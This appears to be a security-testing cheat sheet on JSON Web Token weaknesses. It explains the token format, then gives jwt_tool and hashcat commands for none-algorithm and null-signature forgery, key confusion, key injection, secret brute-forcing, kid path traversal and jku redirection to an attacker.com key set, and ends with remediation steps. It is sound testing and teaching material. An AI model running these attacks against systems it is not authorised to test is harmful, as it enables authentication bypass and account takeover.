# JSON Web Token (JWT) Overview

## What is JWT?

JSON Web Token (JWT, RFC 7519) is compact, self-contained format for securely transmitting information between parties as signed JSON object. JWTs are widely used for authentication and authorization. Security vulnerabilities arise from weak secrets, algorithm confusion, missing signature validation, and header injection attacks.

## JWT Format

`Base64(Header).Base64(Payload).Base64(Signature)`

### Header

```json
{"typ": "JWT", "alg": "HS256"}
```

| Parameter | Description |
|-----------|-------------|
| alg | Cryptographic algorithm (HS256, RS256, ES256, none) |
| kid | Key ID — identifies which key to use for verification |
| jku | JWK Set URL — points to JWKS endpoint |
| jwk | JSON Web Key — embedded public key |
| x5u | X.509 URL |
| x5c | X.509 Certificate Chain |

### Payload Claims

| Claim | Description |
|-------|-------------|
| iss | Issuer |
| exp | Expiration timestamp (seconds) |
| iat | Issued at time |
| nbf | Not before time |
| jti | Unique identifier (replay prevention) |
| sub | Subject |
| aud | Audience |

## Attack Surface

- Weak/guessable HMAC secrets
- Algorithm confusion (RS256 → HS256)
- Missing signature verification
- `none` algorithm acceptance
- Header injection (`kid`, `jku`, `jwk`)
- Expired token acceptance
- Secret key disclosure in source code or configuration

## Key Techniques

### None Algorithm (CVE-2015-9235)

Set algorithm to `none`/`None`/`NONE`/`nOnE` and remove signature:

```bash
python3 jwt_tool.py JWT_HERE -X a
```

### Null Signature (CVE-2020-28042)

Submit JWT with empty signature (trailing dot):

```bash
python3 jwt_tool.py JWT_HERE -X n
```

### Key Confusion RS256 → HS256 (CVE-2016-5431)

Use RSA public key as HMAC secret:

```bash
python3 jwt_tool.py JWT_HERE -X k -pk my_public.pem
```

Obtain public key: `openssl s_client -connect example.com:443 | openssl x509 -pubkey -noout`

### Key Injection (CVE-2018-0114)

Embed attacker's public key in `jwk` header:

```bash
python3 jwt_tool.py JWT_HERE -X i
```

### Recover Public Key from Two Signed JWTs

```bash
docker run -it ttervoort/jws2pubkey "JWT1" "JWT2" | tee pubkey.jwk
```

### Secret Brute-Force

```bash
# jwt_tool
python3 jwt_tool.py JWT_HERE -d /tmp/wordlist -C

# hashcat
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
hashcat -a 0 -m 16500 jwt.txt passlist.txt -r rules/best64.rule
hashcat -a 3 -m 16500 jwt.txt ?u?l?l?l?l?l?l?l -i --increment-min=6
```

Common secrets list: [wallarm/jwt-secrets](https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list)

### kid Claim Misuse

Point `kid` to file with known content:

```bash
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
python3 jwt_tool.py <JWT> -I -hc kid -hv "/proc/sys/kernel/randomize_va_space" -S hs256 -p "2"
```

Also test for SQL injection and command injection via `kid`.

### jku Header Injection

Replace `jku` with attacker-controlled JWKS URL:

```bash
python3 jwt_tool.py JWT_HERE -X s -ju http://attacker.com/jwks.json
```

Common JWKS endpoints: `/jwks.json`, `/.well-known/jwks.json`, `/openid/connect/jwks.json`

## Tools

| Tool | Description |
|------|-------------|
| [ticarpi/jwt_tool](https://github.com/ticarpi/jwt_tool) | JWT testing, tweaking, and cracking toolkit; offline dictionary attack: `python3 jwt_tool.py JWT_HERE -C -d wordlist.txt`; install: `pip3 install jwt_tool` |
| [hashcat](https://hashcat.net/) | Offline JWT secret cracking (mode 16500): `hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt`; install: `sudo apt install hashcat` |
| [SecuraBV/jws2pubkey](https://github.com/SecuraBV/jws2pubkey) | Recover RSA public key from two JWTs |
| [Caido JWT Analyzer plugin](https://caido.io/plugins) | Caido plugin for JWT inspection and testing |
| [jwt.io](https://jwt.io/) | Online JWT encoder/decoder |

## Remediation

- Use strong, random secrets (256+ bits for HMAC)
- Enforce algorithm on server side (never trust `alg` from token)
- Reject `none` algorithm
- Validate `kid`, `jku`, `jwk` headers against allowlists
- Set and enforce token expiration (`exp`)
- Use asymmetric algorithms (RS256/ES256) for distributed systems
- Never embed sensitive data in JWT payloads (they are only base64-encoded, not encrypted)

## References

- [Critical vulnerabilities in JSON Web Token libraries - Tim McLean - March 31, 2015](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/)
- [Attacking JWT authentication - Sjoerd Langkemper - September 28, 2016](https://www.sjoerdlangkemper.nl/2016/09/28/attacking-jwt-authentication/)
- [JSON Web Token Vulnerabilities - 0xn3va - March 27, 2022](https://0xn3va.gitbook.io/cheat-sheets/web-application/json-web-token-vulnerabilities)
- [JWT Hacking 101 - TrustFoundry - December 8, 2017](https://trustfoundry.net/jwt-hacking-101/)
